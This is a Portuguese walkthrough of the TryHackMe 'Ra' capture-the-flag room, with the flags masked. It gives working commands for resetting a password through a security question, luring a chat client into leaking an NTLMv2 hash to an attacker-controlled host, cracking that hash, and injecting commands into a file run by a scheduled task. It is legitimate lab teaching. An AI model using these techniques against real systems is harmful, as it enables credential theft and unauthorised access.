# Ra

[Abrir a sala no TryHackMe](https://tryhackme.com/room/ra)

Esta sala combina recuperação de conta por pergunta de segurança, SMB, mensagens XMPP, captura NTLMv2 e injeção de comandos numa tarefa agendada do Windows. Use o IP exibido na sua instância como `<IP>` e o endereço da sua máquina na VPN como `<VPN_IP>`. A máquina pode demorar alguns minutos para iniciar todos os serviços.

## 1. Reconhecer o domínio e obter a primeira flag

```bash
nmap -Pn -sT -sV -p 53,80,88,135,139,389,445,636,5222,5985 <IP>
curl -s http://<IP>/
curl -s http://<IP>/reset.asp
```

O IIS anuncia a infraestrutura WindCorp. A página inicial mostra `lilyle` e uma fotografia cujo nome contém o nome do animal dela. Na página de recuperação, escolha a pergunta sobre o animal de estimação e envie `username`, `question` e `secret` ao formulário. A resposta entrega uma nova senha da conta.

```bash
curl -s -d 'username=lilyle&question=3&secret=<NOME_DO_ANIMAL>' \
  http://<IP>/check.asp

netexec smb <IP> -d windcorp.thm -u lilyle -p '<SENHA_REDEFINIDA>' --shares
smbclient //<IP>/Shared -U 'windcorp/lilyle%<SENHA_REDEFINIDA>'
```

No compartilhamento `Shared`, leia `Flag 1.txt`. Os instaladores `spark_2_8_3` no mesmo diretório indicam o serviço a investigar em seguida.

## 2. Capturar a autenticação do chat e obter a segunda flag

A porta 5222 oferece XMPP. O cliente Spark 2.8.3 processa uma imagem externa enviada numa conversa e pode autenticar automaticamente no servidor HTTP da imagem. Prepare o Responder na interface **da sua própria VPN**. Se a VPN estiver somente no Windows e a Kali estiver em WSL, o retorno HTTP precisa alcançar a Kali; uma conexão OpenVPN temporária diretamente na Kali resolveu essa etapa no nosso ambiente. Evite manter duas conexões com o mesmo perfil ativas depois da captura, pois elas podem disputar o mesmo IP.

```bash
sudo responder -I tun0
```

Entre no XMPP com `lilyle` e a senha redefinida. Envie uma mensagem para `buse@fire.windcorp.thm` que contenha uma tag de imagem com o IP da sua VPN:

```text
Hey!! <img src=http://<VPN_IP>/a.png>
```

O [script XMPP usado nesta resolução](scripts/ra_xmpp.py) faz a conexão e o envio sem instalar uma interface gráfica ou bibliotecas externas. Execute-o em outro terminal; ele espera `<IP>`, a senha da conta `lilyle` e `<VPN_IP>` nessa ordem. O script não contém senhas nem flags fixas.

```bash
python3 scripts/ra_xmpp.py \
  <IP> '<SENHA_REDEFINIDA>' <VPN_IP>
```

O Responder grava a resposta NTLMv2 de `buse` em um arquivo `HTTP-NTLMv2-<IP>.txt`. Quebre essa captura com uma lista de senhas e use a credencial obtida para acessar o compartilhamento `Users` ou o WinRM:

```bash
john /usr/share/responder/logs/HTTP-NTLMv2-<IP>.txt \
  --wordlist=/usr/share/wordlists/rockyou.txt \
  --format=netntlmv2

smbclient //<IP>/Users -U 'windcorp/buse%<SENHA_ENCONTRADA>'
```

Leia `buse/Desktop/Flag 2.txt` no compartilhamento.

## 3. Explorar a tarefa agendada e obter a última flag

Com a conta `buse`, confirme a associação ao grupo `Account Operators` e examine `C:\scripts\checkservers.ps1`. O script lê `C:\Users\brittanycr\hosts.txt`, insere cada linha no comando `Test-Connection` e o executa com `Invoke-Expression`. O arquivo fica sob uma conta cujo acesso pode ser redefinido por `Account Operators`.

```bash
netexec winrm <IP> -d windcorp.thm -u buse -p '<SENHA_ENCONTRADA>' \
  -X 'whoami /groups'
netexec winrm <IP> -d windcorp.thm -u buse -p '<SENHA_ENCONTRADA>' \
  -X 'Get-Content C:\scripts\checkservers.ps1 | Select-Object -Skip 23 -First 18'
```

Redefina a senha de `brittanycr` **somente na instância da sala**, entre no compartilhamento e faça uma cópia de `hosts.txt` antes de editá-lo:

```bash
netexec winrm <IP> -d windcorp.thm -u buse -p '<SENHA_ENCONTRADA>' \
  -X 'net user brittanycr <SENHA_TEMPORARIA> /domain'
smbclient //<IP>/Users -U 'windcorp/brittanycr%<SENHA_TEMPORARIA>' \
  -c 'cd brittanycr; get hosts.txt hosts-original.txt'
```

Uma linha iniciada por um host e seguida de `;` permite inserir outro comando. Termine com um novo `Test-Connection -ComputerName` para absorver os parâmetros `-Count 1 -ea silentlycontinue` que o script acrescenta. Esta linha copia somente a flag do administrador para uma pasta acessível à conta `brittanycr`:

```text
google.com; Copy-Item C:\Users\Administrator\Desktop\Flag3.txt C:\Users\brittanycr\ra-flag3.txt; Test-Connection -ComputerName google.com
```

Salve a linha como `hosts-injecao.txt` e envie-a com `smbclient`:

```bash
smbclient //<IP>/Users -U 'windcorp/brittanycr%<SENHA_TEMPORARIA>' \
  -c 'cd brittanycr; put hosts-injecao.txt hosts.txt'
```

Após o próximo ciclo da tarefa, obtenha `brittanycr/ra-flag3.txt`. Restaure o arquivo original e remova a cópia da flag ao concluir:

```bash
smbclient //<IP>/Users -U 'windcorp/brittanycr%<SENHA_TEMPORARIA>' \
  -c 'cd brittanycr; get ra-flag3.txt; put hosts-original.txt hosts.txt; del ra-flag3.txt'
```

## Perguntas e respostas mascaradas

| Tarefa | # | Pergunta | Resposta mascarada |
| --- | --- | --- | --- |
| 1 | 1 | Flag 1 | `THM{466...}` |
| 1 | 2 | Flag 2 | `THM{6f6...}` |
| 1 | 3 | Flag 3 | `THM{ba3...}` |

## Arquivos auxiliares

- [ra_xmpp.py](scripts/ra_xmpp.py) - Interage com o serviço XMPP da sala Ra.
